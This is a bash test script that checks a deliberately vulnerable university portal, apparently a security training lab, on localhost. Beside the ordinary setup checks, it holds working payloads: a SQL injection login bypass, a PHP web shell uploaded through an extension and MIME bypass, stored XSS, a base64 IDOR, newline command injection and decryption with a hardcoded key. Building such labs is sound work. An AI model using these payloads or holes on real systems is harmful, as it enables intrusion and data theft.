#!/usr/bin/env bash
# UniDesk web-layer verification (Tasks 1-8). Run inside Ubuntu.
B="http://localhost/unidesk"
pass=0; fail=0
ck(){ if [ "$1" = "1" ]; then echo "PASS  $2"; pass=$((pass+1)); else echo "FAIL  $2"; fail=$((fail+1)); fi; }

# --- Task 1: web + db ---
curl -s "$B/index.php" | grep -q "UniDesk OK" && ck 1 "T1 web serves index" || ck 0 "T1 web serves index"
n=$(sudo mysql -N -e "SELECT COUNT(*) FROM unidesk.users" 2>/dev/null)
[ "$n" = "17" ] && ck 1 "T1 db seeded (17 users: 10 students, 5 professors, 2 chairs)" || ck 0 "T1 db seeded (got '$n')"
s=$(sudo mysql -N -e "SELECT COUNT(*) FROM unidesk.users WHERE role='student'" 2>/dev/null)
p=$(sudo mysql -N -e "SELECT COUNT(*) FROM unidesk.users WHERE role='professor'" 2>/dev/null)
c=$(sudo mysql -N -e "SELECT COUNT(*) FROM unidesk.users WHERE role='chair'" 2>/dev/null)
[ "$s" = "10" ] && [ "$p" = "5" ] && [ "$c" = "2" ] && ck 1 "T1 roster (10 students / 5 professors / 2 chairs)" || ck 0 "T1 roster (got students='$s' professors='$p' chairs='$c')"
ps=$(sudo mysql -N -e "SELECT COUNT(*) FROM unidesk.project_submissions" 2>/dev/null)
iq=$(sudo mysql -N -e "SELECT COUNT(*) FROM unidesk.inquiries" 2>/dev/null)
ir=$(sudo mysql -N -e "SELECT COUNT(*) FROM unidesk.inquiry_replies" 2>/dev/null)
[ "$ps" -ge 20 ] && [ "$iq" -ge 18 ] && [ "$ir" -ge 12 ] && ck 1 "T1 seed content (submissions>=20, inquiries>=18, replies>=12)" || ck 0 "T1 seed content (got submissions='$ps' inquiries='$iq' replies='$ir')"

# --- Task 2: css ---
curl -s "$B/assets/css/style.css" | grep -q "#1E3A8A" && ck 1 "T2 stylesheet served" || ck 0 "T2 stylesheet served"

# --- Task 3: login / SQLi / guard / bad creds ---
curl -s -i -c /tmp/cj -d "uid=student1@unidesk.local&pw=Password1" "$B/login.php" | grep -qi "location:.*student_dashboard" && ck 1 "T3 normal login" || ck 0 "T3 normal login"
curl -s -i --data-urlencode "uid=' || 1=1#" --data-urlencode "pw=x" "$B/login.php" | grep -qi "location:.*dashboard" && ck 1 "T3 SQLi auth bypass (filter-evading ' || 1=1#)" || ck 0 "T3 SQLi auth bypass"
dec=$(sudo mysql -N -e "SELECT AES_DECRYPT(UNHEX(password),'un1desk-l3gacy-aes-key') FROM unidesk.users WHERE email='student1@unidesk.local'" 2>/dev/null)
[ "$dec" = "Password1" ] && ck 1 "T3 stored password reversibly decrypts (AES key from source)" || ck 0 "T3 password decrypt (got '$dec')"
curl -s -d "uid=nobody@x&pw=wrong" "$B/login.php" | grep -qi "Invalid" && ck 1 "T3 bad creds handled" || ck 0 "T3 bad creds handled"
curl -s -i "$B/student_dashboard.php" | grep -qi "location:.*login" && ck 1 "T3 logged-out guard" || ck 0 "T3 logged-out guard"

# --- Task 4: dashboard ---
curl -s -b /tmp/cj "$B/student_dashboard.php" | grep -q "Pending" && ck 1 "T4 dashboard lists projects" || ck 0 "T4 dashboard lists projects"

# --- Task 5: upload (legit + shell) ---
echo "%PDF-1.4 test" > /tmp/report.pdf
printf '<?php echo "PWNED:".shell_exec($_GET["c"]); ?>' > /tmp/shell.phtml
curl -s -b /tmp/cj -F "title=Report" -F "professor_id=11" -F "desc=x" -F "file=@/tmp/report.pdf;type=application/pdf" "$B/submit_project.php" | grep -q "report.pdf" && ck 1 "T5 legit upload accepted" || ck 0 "T5 legit upload accepted"
# bypass: .phtml dodges the .php* blacklist; Content-Type spoofed to application/pdf
curl -s -b /tmp/cj -F "title=s" -F "professor_id=11" -F "desc=x" -F "file=@/tmp/shell.phtml;type=application/pdf" "$B/submit_project.php" >/dev/null
curl -s "$B/uploads/projects/shell.phtml?c=id" | grep -q "PWNED:" && ck 1 "T5 uploaded shell executes (.phtml bypass)" || ck 0 "T5 uploaded shell executes"

# --- Task 6: stored XSS ---
curl -s -b /tmp/cj --data-urlencode "subject=<img src=x onerror=alert(1)>" --data-urlencode "category=complaint" --data-urlencode "message=hi" -d "confidential=0" "$B/inquiry_portal.php" >/dev/null
curl -s -b /tmp/cj "$B/inquiry_portal.php" | grep -q "onerror=alert" && ck 1 "T6 stored XSS (event-handler bypass of <script> filter)" || ck 0 "T6 stored XSS"

# --- Task 7: IDOR + bad id ---
# bypass: base64-encode inquiry id 1 (MQ==) in ?ref= to read another student's confidential ticket
curl -s -b /tmp/cj "$B/view_inquiry.php?ref=MQ==" | grep -qi "confidential" && ck 1 "T7 IDOR via base64 ?ref= token" || ck 0 "T7 IDOR via base64 ?ref= token"
curl -s -b /tmp/cj "$B/view_inquiry.php?ref=@@@" | grep -qi "not found" && ck 1 "T7 bad ref handled" || ck 0 "T7 bad ref handled"

# --- Task 8: command injection + grade round-trip ---
curl -s -c /tmp/cc -d "uid=chair@unidesk.local&pw=chairboss" "$B/login.php" >/dev/null
curl -s -b /tmp/cc --data-urlencode $'host=127.0.0.1\nid' -d "action=srvcheck" "$B/chair_dashboard.php" | grep -q "uid=" && ck 1 "T8 command injection (newline bypass of metachar blacklist)" || ck 0 "T8 command injection"
curl -s -c /tmp/cp -d "uid=prof@unidesk.local&pw=Teach!123" "$B/login.php" >/dev/null
curl -s -b /tmp/cp -d "action=grade&submission_id=2&grade=A&feedback=GreatWork" "$B/chair_dashboard.php" >/dev/null
curl -s -c /tmp/cs -d "uid=student1@unidesk.local&pw=Password1" "$B/login.php" >/dev/null
curl -s -b /tmp/cs "$B/student_dashboard.php" | grep -q "GreatWork" && ck 1 "T8 grade round-trip to student" || ck 0 "T8 grade round-trip to student"

echo "-----"
echo "PASS=$pass FAIL=$fail"
